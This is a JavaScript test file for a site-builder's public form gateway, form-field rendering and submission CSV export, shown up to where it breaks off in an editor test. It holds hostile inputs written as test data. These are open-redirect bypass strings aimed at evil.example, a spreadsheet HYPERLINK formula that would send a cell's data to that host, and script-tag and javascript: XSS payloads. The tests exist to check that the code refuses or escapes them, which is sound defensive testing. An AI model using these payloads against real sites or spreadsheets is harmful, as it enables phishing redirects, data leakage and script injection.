// The public form endpoint: only forms that take submissions, redirects only to the site, and the
// CSV download of submissions safe to open in a spreadsheet.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { registerHooks } from 'node:module';
import { createGateway } from '../gateway/core.js';
import { githubStorage } from '../gateway/storage/github.js';
import { fakeGitHub } from './fake-github.js';
import { csv } from '../admin/csv.js';
import { build, createContext, fields } from '../lib/index.js';
import { schema, nextFormFieldName, validateField, validateFields } from '../lib/schema.js';
import { check, checkContent } from '../lib/check.js';
import { fieldIssues, collectSaveErrors } from '../admin/limits.js';

const libDir = new URL('../lib/', import.meta.url);
registerHooks({
  resolve: (specifier, context, next) => {
    if (specifier === 'werft') return next(new URL('index.js', libDir).href, context);
    if (specifier.startsWith('werft/')) return next(new URL(`${specifier.slice(6)}.js`, libDir).href, context);
    return next(specifier, context);
  },
});
const { pageRenderer } = await import('../admin/visual-map.js');
const { buildForm } = await import('../admin/visual-form.js');

const json = (data) => `${JSON.stringify(data)}\n`;

function site(settings = { title: 'Salon', url: 'https://www.salon.example/' }) {
  const hub = fakeGitHub();
  hub.seed({
    'content/settings/site.json': json(settings),
    'content/forms/anfrage.json': json({ title: 'Anfrage', receive: true }),
    'content/forms/newsletter.json': json({ title: 'Newsletter' }),
    'content/forms/aus.json': json({ title: 'Aus', receive: false }),
  });
  const gateway = createGateway({ storage: githubStorage({ owner: hub.owner, repo: hub.repo, token: 't', api: hub.api, fetch: hub.fetch }), secret: 'x'.repeat(32), site: { name: 'Salon', contentDir: 'content' } });
  const send = (form, fields, headers = {}) => gateway(new Request(`https://salon.pages.dev/api/werft/forms/${form}`, { method: 'POST', headers, body: new URLSearchParams(fields) }));
  const stored = () => (hub.history('werft-submissions') ? [...hub.history('werft-submissions')].join('\n') : '');
  return { gateway, send, stored };
}

test('rejects a form body stream over 64 KiB without a declared length', async () => {
  const { gateway, stored } = site();
  const body = new ReadableStream({
    start(controller) {
      const encode = new TextEncoder();
      controller.enqueue(encode.encode('email=v%40example.org&_ignored='));
      controller.enqueue(encode.encode('x'.repeat(64 * 1024)));
      controller.close();
    },
  });
  const response = await gateway(new Request('https://salon.pages.dev/api/werft/forms/anfrage', {
    method: 'POST', headers: { 'content-type': 'application/x-www-form-urlencoded', accept: 'application/json' },
    body, duplex: 'half',
  }));
  assert.equal(response.status, 413);
  assert.equal(stored(), '');
});

test('a form takes submissions only when it says so', async () => {
  const { send, stored } = site();
  for (const form of ['newsletter', 'aus']) {
    for (const accept of ['application/json', 'text/html']) {
      const response = await send(form, { email: 'bot@spam.test' }, { accept });
      assert.equal(response.status, 404, `${form} ${accept}`);
    }
    assert.equal((await send(form, { email: 'bot@spam.test', _gotcha: 'x', _redirect: '/danke.html' })).status, 404, 'not even a bot\'s reply');
  }
  assert.doesNotMatch(stored(), /bot@spam/);
  assert.equal((await send('anfrage', { email: 'v@example.org' }, { accept: 'application/json' })).status, 201);
  assert.match(stored(), /v@example\.org/);
});

test('a plain form post leads only to pages of the site', async () => {
  const { send } = site();
  const location = async (fields, referer) => (await send('anfrage', { email: 'v@example.org', ...fields }, referer ? { referer } : {})).headers.get('location');
  assert.equal(await location({ _redirect: '/danke.html' }, 'https://www.salon.example/kontakt.html'), 'https://www.salon.example/danke.html', 'the site\'s own address');
  assert.equal(await location({ _redirect: '/danke.html' }, 'https://salon.pages.dev/kontakt.html'), 'https://salon.pages.dev/danke.html', 'the gateway\'s host');
  assert.equal(await location({ _gotcha: '1', _redirect: '/x' }, 'https://evil.example/page'), 'https://www.salon.example/x', 'another host\'s referer is not followed');
  assert.equal(await location({ _redirect: '/danke.html' }), 'https://www.salon.example/danke.html', 'without a referer: the site\'s address');
  for (const redirect of ['//evil.example/', '/\\evil.example', '/\t/evil.example', '/\n/evil.example', ' //evil.example', '/a b', 'https://evil.example/', '/.//evil.example', '/..//evil.example', '/%2e//evil.example']) {
    const response = await send('anfrage', { email: 'v@example.org', _redirect: redirect }, { referer: 'https://www.salon.example/kontakt.html' });
    assert.deepEqual([response.status, response.headers.get('location')], [201, null], JSON.stringify(redirect));
  }
  const foreign = await send('anfrage', { email: 'v@example.org' }, { referer: 'https://evil.example/page' });
  assert.doesNotMatch(await foreign.text(), /evil\.example|<a /, 'no link back to another host');
  const own = await send('anfrage', { email: 'v@example.org' }, { referer: 'https://www.salon.example/kontakt.html' });
  assert.match(await own.text(), /<a href="https:\/\/www\.salon\.example\/kontakt\.html">Zurück<\/a>/);
  // Without the setting `url`, only the gateway's own host.
  const bare = site({ title: 'Salon' });
  const response = await bare.send('anfrage', { email: 'v@example.org', _redirect: '/danke.html' }, { referer: 'https://evil.example/page' });
  assert.equal(response.headers.get('location'), 'https://salon.pages.dev/danke.html');
});

test('the CSV of submissions turns no cell into a formula', () => {
  const text = csv([['Eingegangen', 'Name', 'Nachricht'], ['2026-06-01T10:00:00.000Z', '=HYPERLINK("https://evil.example/?"&A2,"Details")', '+49 30 123'], ['x', '-1', '@SUM(A1)'], ['\nLine', '\tTab', '\rReturn'], [' =x', ' +x', ' -x', ' @x'], ['x', 'a=b', 'Ä "Zitat"']]);
  assert.equal(text, '﻿"Eingegangen";"Name";"Nachricht"\r\n'
    + '"2026-06-01T10:00:00.000Z";"\'=HYPERLINK(""https://evil.example/?""&A2,""Details"")";"\'+49 30 123"\r\n'
    + '"x";"\'-1";"\'@SUM(A1)"\r\n'
    + '"\'\nLine";"\'\tTab";"\'\rReturn"\r\n'
    + '"\' =x";"\' +x";"\' -x";"\' @x"\r\n'
    + '"x";"a=b";"Ä ""Zitat"""\r\n');
});

function memoryStore(entries) {
  return {
    async list(dir) {
      const prefix = `${dir}/`;
      return Object.keys(entries).filter((p) => p.startsWith(prefix)).map((p) => p.slice(prefix.length)).sort();
    },
    async readText(p) {
      if (!(p in entries)) throw Object.assign(new Error(`Missing ${p}`), { code: 'ENOENT' });
      return entries[p];
    },
    async readBytes(p) { return new TextEncoder().encode(await this.readText(p)); },
  };
}

const ALL_FIELDS_FORM = {
  title: 'Kontakt',
  receive: true,
  button: 'Nachricht senden',
  redirect: 'danke.html',
  fields: [
    { type: 'text', label: 'Ihr Name', required: true, placeholder: 'Vor- und Nachname', hint: 'Wie dürfen wir Sie ansprechen?' },
    { type: 'email', label: 'E-Mail-Adresse', required: true },
    { type: 'tel', label: 'Telefonnummer', hint: 'Optional für einen Rückruf' },
    { type: 'select', label: 'Anliegen', required: true, options: 'Beratung\nTermin\nSonstiges' },
    { type: 'checkbox', label: 'Rückruf gewünscht' },
    { type: 'textarea', label: 'Ihre Nachricht', required: true, placeholder: 'Worum geht es?' },
    { type: 'consent', label: 'Ich habe die Datenschutzerklärung gelesen und stimme zu.', privacy_url: 'datenschutz.html', required: true },
  ],
};

test('the default form schema offers all seven field types and lets themes extend formFields', () => {
  const formBlock = { label: 'Formular', fields: [fields.relation('form', 'Formular', 'forms')], render: () => '' };
  const auto = schema({ site: { name: 'S' }, theme: { blocks: { form: formBlock } } }).collections.find((c) => c.name === 'forms');
  assert.ok(auto, 'a theme with a form relation gets the forms collection without declaring formFields');
  assert.deepEqual(auto.fields.find((f) => f.name === 'fields').types.map((t) => [t.name, t.label]), [
    ['text', 'Text'],
    ['email', 'E-Mail'],
    ['tel', 'Telefon'],
    ['select', 'Auswahl'],
    ['checkbox', 'Ankreuzen'],
    ['textarea', 'Nachricht'],
    ['consent', 'Einwilligung'],
  ]);
  const extended = schema({
    site: { name: 'S' },
    theme: { blocks: {}, formFields: [fields.string('intro', 'Einleitung'), fields.string('button', 'Absenden-Text')] },
  }).collections.find((c) => c.name === 'forms');
  assert.deepEqual(extended.fields.map((f) => f.name), ['intro', 'button', 'title', 'fields', 'redirect', 'receive', 'store', 'thanks', 'notify'], 'theme formFields stay first in their declared order');
  assert.equal(extended.fields.find((f) => f.name === 'button').label, 'Absenden-Text', 'theme field overrides default of the same name');
  assert.equal(schema({ site: { name: 'S' }, theme: { blocks: { form: formBlock }, formFields: false } }).collections.find((c) => c.name === 'forms'), undefined);
  assert.equal(nextFormFieldName('email', []), 'email');
  assert.equal(nextFormFieldName('email', [{ name: 'email' }]), 'email_2');
  assert.equal(nextFormFieldName('consent', [{ name: 'einwilligung' }, { name: 'einwilligung_2' }]), 'einwilligung_3');
});

test('ctx.formFields and ctx.formHidden render accessible controls, pass werft check, and submit cleanly to the gateway', async () => {
  const theme = {
    blocks: {
      form: {
        label: 'Formular',
        fields: [fields.relation('form', 'Formular', 'forms')],
        render: (s, ctx) => {
          const form = ctx.form(s.form);
          if (!form) return ctx.html``;
          return ctx.html`<form method="post" action="/api/werft/forms/${form.slug}" aria-label="${form.title}">${ctx.formFields(form)}${ctx.formHidden(form)}<button type="submit">${form.button || 'Absenden'}</button></form>`;
        },
      },
    },
    renderPage: (page, ctx) => ctx.html`<!doctype html><html lang="${ctx.lang}"><head><title>${page.title}</title></head><body><main><h1>${page.title}</h1>${ctx.blocks(page.sections)}</main></body></html>`,
  };
  const entries = {
    'content/settings/site.json': json({ title: 'Test', lang: 'de', url: 'https://test.example/' }),
    'content/pages/index.json': json({ title: 'Start', status: 'published', sections: [] }),
    'content/pages/kontakt.json': json({ title: 'Kontakt', status: 'published', sections: [{ type: 'form', form: 'kontakt' }] }),
    'content/pages/danke.json': json({ title: 'Danke', status: 'published', sections: [] }),
    'content/pages/datenschutz.json': json({ title: 'Datenschutz', status: 'published', sections: [] }),
    'content/forms/kontakt.json': json(ALL_FIELDS_FORM),
  };
  const built = await build({ site: { name: 'Test', contentDir: 'content' }, theme, store: memoryStore(entries) });
  const byPath = new Map(built.files.map((f) => [f.path, f.text]));
  const page = byPath.get('kontakt/index.html');
  assert.ok(byPath.has('_werft/form.js'), 'build emits _werft/form.js when ctx.formFields is used');
  assert.doesNotMatch(byPath.get('_werft/form.js'), /noValidate/, 'native validation is kept intact');
  assert.doesNotMatch(page, /data-werft-field\b/, 'wrapper does not collide with visual-map data-werft-field');
  assert.match(page, /<label class="werft-field-label" for="wf-kontakt-text">Ihr Name <span class="werft-field-required" aria-hidden="true">\*<\/span><\/label>/);
  assert.match(page, /<input class="werft-field-input" type="text" id="wf-kontakt-text" name="text" required placeholder="Vor- und Nachname" aria-describedby="wf-kontakt-text-hint">/);
  assert.match(page, /<p class="werft-field-hint" id="wf-kontakt-text-hint">Wie dürfen wir Sie ansprechen\?<\/p>/);
  assert.match(page, /<input class="werft-field-input" type="email" id="wf-kontakt-email" name="email" required autocomplete="email">/);
  assert.match(page, /<input class="werft-field-input" type="tel" id="wf-kontakt-telefon" name="telefon" autocomplete="tel" aria-describedby="wf-kontakt-telefon-hint">/);
  assert.match(page, /<select class="werft-field-input" id="wf-kontakt-auswahl" name="auswahl" required><option value="">– bitte wählen –<\/option><option value="Beratung">Beratung<\/option><option value="Termin">Termin<\/option><option value="Sonstiges">Sonstiges<\/option><\/select>/);
  assert.match(page, /<input class="werft-field-input" type="checkbox" id="wf-kontakt-ankreuzen" name="ankreuzen" value="Ja">/);
  assert.match(page, /<textarea class="werft-field-input" id="wf-kontakt-nachricht" name="nachricht" rows="5" required placeholder="Worum geht es\?"><\/textarea>/);
  assert.match(page, /<input class="werft-field-input" type="checkbox" id="wf-kontakt-einwilligung" name="einwilligung" value="Ja" required>/);
  assert.match(page, /<label class="werft-field-label" for="wf-kontakt-einwilligung">Ich habe die <a class="werft-field-link" href="\.\.\/datenschutz\/">Datenschutzerklärung<\/a> gelesen und stimme zu\. <span class="werft-field-required" aria-hidden="true">\*<\/span><\/label>/);
  assert.match(page, /<input type="text" name="_gotcha" tabindex="-1" autocomplete="off" aria-hidden="true" hidden>/);
  assert.match(page, /<input type="hidden" name="_lang" value="de">/);
  assert.match(page, /<input type="hidden" name="_redirect" value="\/danke\/">/);
  assert.match(page, /<script src="\.\.\/_werft\/form\.js" defer><\/script>/);
  assert.doesNotMatch(page, /cf-turnstile/, 'no Turnstile markup without a configured site key');

  // Visual-map marks rendered form labels cleanly without colliding with the wrapper.
  const mapped = pageRenderer({ site: { name: 'Test', contentDir: 'content' }, theme })(built.content, 'kontakt');
  assert.ok(mapped.texts.some((t) => t.source === 'form:kontakt' && t.value === 'Ihr Name'), 'on-page editor maps form field labels');

  // Content schema validation and HTML accessibility/link check pass with zero errors and warnings.
  const sources = Object.entries(entries).map(([path, text]) => ({ path, text }));
  assert.deepEqual(checkContent({ site: { name: 'Test', contentDir: 'content' }, theme, sources }), []);
  const checked = check({
    files: built.files.map((f) => ({ path: f.path, size: Buffer.byteLength(f.text), text: f.text })),
    site: { name: 'Test' },
    redirects: built.redirects,
    sources,
  });
  assert.deepEqual(checked.findings, []);

  // Submitting the exact field names and hidden inputs rendered by the helpers is accepted by the gateway.
  const hub = fakeGitHub();
  hub.seed(entries);
  const gateway = createGateway({
    storage: githubStorage({ owner: hub.owner, repo: hub.repo, token: 't', api: hub.api, fetch: hub.fetch }),
    secret: 'x'.repeat(32),
    site: { name: 'Test', contentDir: 'content' },
  });
  const formBody = new URLSearchParams({
    text: 'Ada Muster',
    email: 'ada@example.org',
    telefon: '+49 30 123456',
    auswahl: 'Termin',
    ankreuzen: 'Ja',
    nachricht: 'Hallo, ich habe eine Frage.',
    einwilligung: 'Ja',
    _gotcha: '',
    _lang: 'de',
    _redirect: '/danke/',
  });
  const response = await gateway(new Request('https://test.example/api/werft/forms/kontakt', {
    method: 'POST',
    headers: { referer: 'https://test.example/kontakt/' },
    body: formBody,
  }));
  assert.equal(response.status, 303);
  assert.equal(response.headers.get('location'), 'https://test.example/danke/');
  const stored = [...hub.history('werft-submissions')].join('\n');
  assert.match(stored, /"text": "Ada Muster"/);
  assert.match(stored, /"email": "ada@example\.org"/);
  assert.match(stored, /"auswahl": "Termin"/);
  assert.match(stored, /"einwilligung": "Ja"/);
  assert.doesNotMatch(stored, /"_gotcha"|"_lang"|"_redirect"/);
});

test('ctx.formFields escapes editor-provided labels, hints, options, consent text and unsafe URLs', () => {
  const evil = '"><script>alert(1)</script>&"';
  const form = {
    slug: 'evil',
    redirect: 'https://evil.example/phish',
    fields: [
      { type: 'text', label: evil, name: '_bad', placeholder: evil, hint: evil, required: true },
      { type: 'select', label: 'Wahl', options: `<b>One</b>\n"Two" & 'Three'` },
      { type: 'consent', label: `Lies ${evil}`, privacy_url: 'javascript:alert(1)', privacy_label: evil },
      { type: 'consent', label: 'Zustimmen', privacy_url: 'https://example.org/privacy?a=1&b=2', privacy_label: '<Datenschutz>' },
    ],
  };
  const ctx = createContext({
    site: { name: 'S', turnstileSiteKey: '0x4AAA"test' },
    theme: { blocks: {} },
    content: { pages: [{ slug: 'index', title: 'Start', status: 'published' }], posts: [], patterns: [], forms: [form], settings: { lang: 'de' }, menus: {}, redirects: [] },
  }).for({ slug: 'index', title: 'Start' });

  const fieldsHTML = ctx.formFields(form).value;
  const hiddenHTML = ctx.formHidden(form).value;
  assert.doesNotMatch(fieldsHTML, /<script>alert\(1\)<\/script>/, 'no unescaped script tags in labels, hints or placeholders');
  assert.doesNotMatch(fieldsHTML, /<b>One<\/b>/, 'select options are escaped');
  assert.doesNotMatch(fieldsHTML, /javascript:/i, 'javascript: privacy URL is refused');
  assert.doesNotMatch(fieldsHTML, /name="_bad"/, 'leading underscore field names are sanitized for the gateway');
  assert.match(fieldsHTML, /<option value="&lt;b&gt;One&lt;\/b&gt;">&lt;b&gt;One&lt;\/b&gt;<\/option>/);
  assert.match(fieldsHTML, /<a class="werft-field-link" href="https:\/\/example\.org\/privacy\?a=1&amp;b=2">&lt;Datenschutz&gt;<\/a>/);
  assert.doesNotMatch(hiddenHTML, /_redirect/, 'external redirect URL is omitted');
  assert.match(hiddenHTML, /<div class="cf-turnstile" data-sitekey="0x4AAA&quot;test"><\/div>/);
  assert.match(hiddenHTML, /https:\/\/challenges\.cloudflare\.com\/turnstile\/v0\/api\.js/);
});

test('ctx.formFields supports single controls, deduplicates IDs and scripts, and handles languages and default privacy pages', async () => {
  const theme = {
    blocks: {
      split: {
        label: 'Split',
        fields: [],
        render: (_s, ctx) => {
          const form = ctx.form('contact');
          return ctx.html`<form method="post" action="/api/werft/forms/contact">${ctx.formFields(form.fields[0])}${ctx.formFields(form.fields.slice(1))}${ctx.formHidden(form)}<button>Send</button></form>
            <form method="post" action="/api/werft/forms/contact">${ctx.formFields(form)}${ctx.formHidden(form)}<button>Send</button></form>`;
        },
      },
    },
    renderPage: (page, ctx) => ctx.html`<!doctype html><html lang="${ctx.lang}"><head><title>${page.title}</title></head><body><main><h1>${page.title}</h1>${ctx.blocks(page.sections)}</main></body></html>`,
  };
  const entries = {
    'content/settings/site.json': json({ title: 'Site' }),
    'content/pages/index.json': json({ title: 'Start', status: 'published', sections: [] }),
    'content/pages/datenschutz.json': json({ title: 'Datenschutz', status: 'published', sections: [] }),
    'content/pages/danke.json': json({ title: 'Danke', status: 'published', sections: [] }),
    'content/forms/contact.json': json({
      title: 'Kontakt',
      receive: true,
      redirect: 'danke.html',
      fields: [{ type: 'email', label: 'Email', required: true }, { type: 'consent', required: true }],
    }),
    'content/en/pages/index.json': json({ title: 'Home', status: 'published', sections: [{ type: 'split' }] }),
    'content/en/pages/privacy.json': json({ title: 'Privacy', status: 'published', sections: [] }),
    'content/en/pages/danke.json': json({ title: 'Thanks', status: 'published', sections: [] }),
  };
  const built = await build({
    site: { name: 'Site', contentDir: 'content', languages: ['de', 'en'], turnstileSiteKey: 'ts-key' },
    theme,
    store: memoryStore(entries),
  });
  const enIndex = built.files.find((f) => f.path === 'en/index.html').text;
  assert.equal((enIndex.match(/_werft\/form\.js/g) ?? []).length, 1, 'form script is emitted once per page');
  assert.equal((enIndex.match(/challenges\.cloudflare\.com\/turnstile\/v0\/api\.js/g) ?? []).length, 1, 'Turnstile script is emitted once per page');
  assert.match(enIndex, /I have read the <a class="werft-field-link" href="privacy\/">privacy policy<\/a>/, 'English default consent links to the published privacy page');
  assert.match(enIndex, /<input type="hidden" name="_lang" value="en">/);
  assert.match(enIndex, /<input type="hidden" name="_redirect" value="\/en\/danke\/">/);
  // Every rendered control id on the page is unique even with two copies of the form.
  const ids = [...enIndex.matchAll(/\bid="([^"]+)"/g)].map((m) => m[1]);
  assert.equal(new Set(ids).size, ids.length, `duplicate ids: ${ids.join(', ')}`);

  // A build that never calls ctx.formFields omits _werft/form.js.
  const plain = await build({
    site: { name: 'Plain', contentDir: 'content' },
    theme: { blocks: {}, renderPage: (p, ctx) => ctx.html`<!doctype html><html lang="de"><head><title>${p.title}</title></head><body><h1>${p.title}</h1></body></html>` },
    store: memoryStore({ 'content/settings/site.json': json({ title: 'Plain' }), 'content/pages/index.json': json({ title: 'Start', status: 'published' }) }),
  });
  assert.ok(!plain.files.some((f) => f.path === '_werft/form.js'));
});

test('field names stay stable across languages and single-control rendering, IDs never collide with hint/error IDs, and werft check flags missing consent privacy links', async () => {
  const formDef = {
    title: 'Kontakt',
    receive: true,
    fields: [
      { type: 'email', label: 'Zweite E-Mail', hint: 'Optional' },
      { type: 'email', label: 'Haupt-E-Mail', name: 'email', hint: 'Für Antworten' },
      { type: 'text', label: 'Hinweis-Feld', name: 'email_hint' },
      { type: 'consent', required: true },
    ],
  };
  const theme = {
    blocks: {
      oneByOne: {
        label: 'Einzeln',
        fields: [fields.relation('form', 'Formular', 'forms')],
        render: (s, ctx) => {
          const form = ctx.form(s.form);
          return ctx.html`<form method="post" action="/api/werft/forms/${form.slug}">${form.fields.map((f) => ctx.formFields(f))}${ctx.formHidden(form)}<button type="submit">Senden</button></form>`;
        },
      },
      whole: {
        label: 'Ganz',
        fields: [fields.relation('form', 'Formular', 'forms')],
        render: (s, ctx) => {
          const form = ctx.form(s.form);
          return ctx.html`<form method="post" action="/api/werft/forms/${form.slug}">${ctx.formFields(form)}${ctx.formHidden(form)}<button type="submit">Senden</button></form>`;
        },
      },
    },
    renderPage: (page, ctx) => ctx.html`<!doctype html><html lang="${ctx.lang}"><head><title>${page.title}</title></head><body><main><h1>${page.title}</h1>${ctx.blocks(page.sections)}</main></body></html>`,
  };
  const entries = {
    'content/settings/site.json': json({ title: 'Site' }),
    'content/pages/index.json': json({ title: 'Start', status: 'published', sections: [{ type: 'oneByOne', form: 'kontakt' }] }),
    'content/pages/ganz.json': json({ title: 'Ganz', status: 'published', sections: [{ type: 'whole', form: 'kontakt' }] }),
    'content/pages/datenschutz.json': json({ title: 'Datenschutz', status: 'published', sections: [] }),
    'content/forms/kontakt.json': json(formDef),
    'content/en/pages/index.json': json({ title: 'Home', status: 'published', sections: [{ type: 'oneByOne', form: 'kontakt' }] }),
  };
  const built = await build({ site: { name: 'Site', contentDir: 'content', languages: ['de', 'en'] }, theme, store: memoryStore(entries) });
  const namesOf = (htmlText) => [...htmlText.matchAll(/\bname="([^"_][^"]*)"/g)].map((m) => m[1]);
  const idsOf = (htmlText) => [...htmlText.matchAll(/\bid="([^"]+)"/g)].map((m) => m[1]);
  const deSingle = built.files.find((f) => f.path === 'index.html').text;
  const deWhole = built.files.find((f) => f.path === 'ganz/index.html').text;
  const enSingle = built.files.find((f) => f.path === 'en/index.html').text;

  // Explicit `email` is reserved first so the unnamed email gets `email_2`, and single-field,
  // whole-form, German and English rendering all produce the exact same field names.
  assert.deepEqual(namesOf(deSingle), ['email_2', 'email', 'email_hint', 'einwilligung']);
  assert.deepEqual(namesOf(deWhole), ['email_2', 'email', 'email_hint', 'einwilligung']);
  assert.deepEqual(namesOf(enSingle), ['email_2', 'email', 'email_hint', 'einwilligung']);

  // Control, hint and error IDs share one page-level registry so `email` + hint and `email_hint` never collide.
  const ids = idsOf(deSingle);
  assert.equal(new Set(ids).size, ids.length, `duplicate ids: ${ids.join(', ')}`);
  const checked = check({
    files: built.files.map((f) => ({ path: f.path, size: Buffer.byteLength(f.text), text: f.text })),
    site: { name: 'Site', languages: ['de', 'en'] },
    redirects: built.redirects,
    sources: Object.entries(entries).map(([path, text]) => ({ path, text })),
  });
  assert.deepEqual(checked.findings, []);

  // werft check reports a consent field with no privacy_url when no published datenschutz/privacy page exists.
  const noPrivacySources = Object.entries(entries)
    .filter(([p]) => p !== 'content/pages/datenschutz.json')
    .map(([path, text]) => ({ path, text }));
  const findings = checkContent({ site: { name: 'Site', contentDir: 'content', languages: ['de', 'en'] }, theme, sources: noPrivacySources });
  assert.equal(findings.length, 1);
  assert.equal(findings[0].file, 'content/forms/kontakt.json');
  assert.equal(findings[0].field, 'fields[3].privacy_url');
  // A draft datenschutz page does not count as a published privacy page either.
  const draftPrivacy = [...noPrivacySources, { path: 'content/pages/datenschutz.json', text: json({ title: 'Datenschutz', status: 'draft', sections: [] }) }];
  assert.equal(checkContent({ site: { name: 'Site', contentDir: 'content', languages: ['de', 'en'] }, theme, sources: draftPrivacy }).length, 1);
  // Explicit unsafe privacy_url is also reported.
  const unsafePrivacy = noPrivacySources.map((s) => (s.path === 'content/forms/kontakt.json'
    ? { ...s, text: json({ ...formDef, fields: [{ type: 'consent', privacy_url: 'javascript:alert(1)', required: true }] }) }
    : s));
  assert.equal(checkContent({ site: { name: 'Site', contentDir: 'content', languages: ['de', 'en'] }, theme, sources: unsafePrivacy })[0].field, 'fields[0].privacy_url');

  // Scheduled (future publish_date) and expired (past unpublish_date) fallback privacy pages do not satisfy consent.
  const now = new Date('2026-06-15T12:00:00Z');
  const scheduledPrivacy = [...noPrivacySources, { path: 'content/pages/datenschutz.json', text: json({ title: 'Datenschutz', status: 'published', publish_date: '2026-07-01T00:00:00Z', sections: [] }) }];
  assert.equal(checkContent({ site: { name: 'Site', contentDir: 'content', languages: ['de', 'en'] }, theme, sources: scheduledPrivacy, now })[0]?.field, 'fields[3].privacy_url', 'scheduled privacy page is excluded');
  const expiredPrivacy = [...noPrivacySources, { path: 'content/pages/datenschutz.json', text: json({ title: 'Datenschutz', status: 'published', unpublish_date: '2026-06-01T00:00:00Z', sections: [] }) }];
  assert.equal(checkContent({ site: { name: 'Site', contentDir: 'content', languages: ['de', 'en'] }, theme, sources: expiredPrivacy, now })[0]?.field, 'fields[3].privacy_url', 'expired privacy page is excluded');
});

test('adding a field freezes existing unnamed field names, duplicate explicit names are reported in check and editor, and base context deduplicates IDs', () => {
  // 1. An unnamed email field keeps "email" when a second email field is added, and the new one gets "email_2".
  const existing = [{ type: 'email', label: 'Alte E-Mail' }];
  const addedName = nextFormFieldName('email', existing);
  assert.equal(existing[0].name, 'email', 'existing unnamed email field keeps "email"');
  assert.equal(addedName, 'email_2', 'newly added email field gets "email_2"');

  // 2. Duplicate explicit field names are reported by werft check and editor validation without silent renaming.
  const formBlock = { label: 'Formular', fields: [fields.relation('form', 'Formular', 'forms')], render: () => '' };
  const customBlock = { label: 'Custom', fields: [{ name: 'fields', label: 'Felder', widget: 'list', typeKey: 'type', types: [{ name: 'a', label: 'A', widget: 'object', fields: [fields.string('name', 'Name')] }] }], render: () => '' };
  const theme = { blocks: { form: formBlock, custom: customBlock } };
  const formsCollection = schema({ site: { name: 'S' }, theme }).collections.find((c) => c.name === 'forms');
  const formFieldsDef = formsCollection.fields.find((f) => f.name === 'fields');
  assert.equal(formFieldsDef.formFieldsList, true, 'default form fields list carries marker');
  assert.equal(customBlock.fields[0].formFieldsList, undefined, 'unrelated theme list named fields is not marked');

  const dupForm = {
    title: 'Kontakt',
    receive: true,
    fields: [
      { type: 'text', label: 'Erstes', name: 'same' },
      { type: 'text', label: 'Zweites', name: 'same' },
    ],
  };
  const checkFindings = checkContent({
    site: { name: 'S', contentDir: 'content' },
    theme,
    sources: [{ path: 'content/forms/dup.json', text: json(dupForm) }],
  });
  assert.equal(checkFindings.length, 1);
  assert.equal(checkFindings[0].severity, 'warning');
  assert.equal(checkFindings[0].field, 'fields[1].name');
  assert.match(checkFindings[0].message, /„same“.*doppelt/);

  // Duplicate field names are reported as warnings and do not block saving a title-only edit.
  const editedDupForm = { ...dupForm, title: 'Geänderter Titel' };
  const editorIssues = fieldIssues(editedDupForm.fields, formFieldsDef, validateField);
  assert.equal(editorIssues.errors.length, 0);
  assert.equal(editorIssues.warnings.length, 1);
  assert.equal(editorIssues.warnings[0].detail.kind, 'duplicateFieldName');
  assert.deepEqual(editorIssues.warnings[0].path, ['fields', 1, 'name']);
  const saveErrors = collectSaveErrors([{ path: 'content/forms/dup.json', source: 'form:dup', entryTitle: 'Geänderter Titel', fields: formsCollection.fields, data: editedDupForm }], validateFields);
  assert.equal(saveErrors.length, 0);

  // Renderer does not silently rename explicit duplicate names, and base context deduplicates IDs across calls.
  const dupWithSlug = { slug: 'dup', ...dupForm };
  const baseCtx = createContext({
    site: { name: 'S' },
    theme,
    content: { pages: [{ slug: 'a', title: 'A', status: 'published' }, { slug: 'b', title: 'B', status: 'published' }], posts: [], patterns: [], forms: [dupWithSlug], settings: { lang: 'de' }, menus: {}, redirects: [] },
  });
  const firstBase = baseCtx.formFields(dupWithSlug).value;
  const secondBase = baseCtx.formFields(dupWithSlug).value;
  assert.deepEqual([...firstBase.matchAll(/\bname="([^"]+)"/g)].map((m) => m[1]), ['same', 'same'], 'explicit duplicate names are not silently renamed');
  const baseIds = [...`${firstBase}${secondBase}`.matchAll(/\bid="([^"]+)"/g)].map((m) => m[1]);
  assert.equal(new Set(baseIds).size, baseIds.length, `duplicate IDs on base context: ${baseIds.join(', ')}`);
  // Separate page contexts keep independent ID registries.
  const pageA = baseCtx.for({ slug: 'a', title: 'A' }).formFields(dupWithSlug).value;
  const pageB = baseCtx.for({ slug: 'b', title: 'B' }).formFields(dupWithSlug).value;
  assert.equal(pageA.match(/\bid="([^"]+)"/)[1], pageB.match(/\bid="([^"]+)"/)[1]);
});

test('consent privacy check is limited to werft formFieldsList, not theme-defined fields lists', () => {
  const customFieldsList = {
    name: 'fields',
    label: 'Felder',
    widget: 'list',
    typeKey: 'type',
    types: [{ name: 'consent', label: 'Zustimmung', widget: 'object', fields: [fields.string('label', 'Text')] }],
  };
  const customTheme = {
    formFields: [customFieldsList],
    blocks: { custom: { label: 'Eigen', fields: [customFieldsList], render: () => '' } },
  };
  const findings = checkContent({
    site: { name: 'Site', contentDir: 'content' },
    theme: customTheme,
    sources: [
      { path: 'content/forms/custom.json', text: json({ title: 'Eigen', fields: [{ type: 'consent', label: 'OK' }] }) },
      { path: 'content/pages/index.json', text: json({ title: 'Start', sections: [{ type: 'custom', fields: [{ type: 'consent', label: 'OK' }] }] }) },
    ],
  });
  assert.deepEqual(findings, []);
});

test('editor highlights duplicate field names as warnings and freezes unnamed field names on move and remove', async (t) => {
  const prevDocument = globalThis.document;
  const makeNode = (tag) => {
    const attrs = new Map();
    const listeners = new Map();
    const classes = new Set();
    let classNameVal = '';
    const syncClasses = (val) => {
      classNameVal = val;
      classes.clear();
      for (const c of String(val || '').split(/\s+/).filter(Boolean)) classes.add(c);
    };
    const matchesSelector = (n, sel) => {
      if (sel === '[data-field-path]') return n.dataset?.fieldPath !== undefined;
      if (sel === '.ve-field-msg') return n.classList?.contains('ve-field-msg');
      if (sel === '.ve-field-meta') return n.classList?.contains('ve-field-meta');
      if (sel === '.ve-field-count:not([hidden])') return n.classList?.contains('ve-field-count') && !n.hidden;
      if (sel === 'input, select, textarea') return ['input', 'select', 'textarea'].includes(n.localName);
      return false;
    };
    const walk = (n, out = []) => {
      for (const c of n.children) {
        if (c && typeof c === 'object') { out.push(c); walk(c, out); }
      }
      return out;
    };
    const node = {
      localName: tag,
      children: [],
      dataset: {},
      hidden: false,
      get className() { return [...classes].join(' ') || classNameVal; },
      set className(v) { syncClasses(v); },
      get lastChild() { return this.children[this.children.length - 1] ?? null; },
      classList: {
        add: (...names) => names.forEach((n) => classes.add(n)),
        remove: (...names) => names.forEach((n) => classes.delete(n)),
        contains: (name) => classes.has(name),
        toggle: (name, on) => (on ? classes.add(name) : classes.delete(name)),
      },
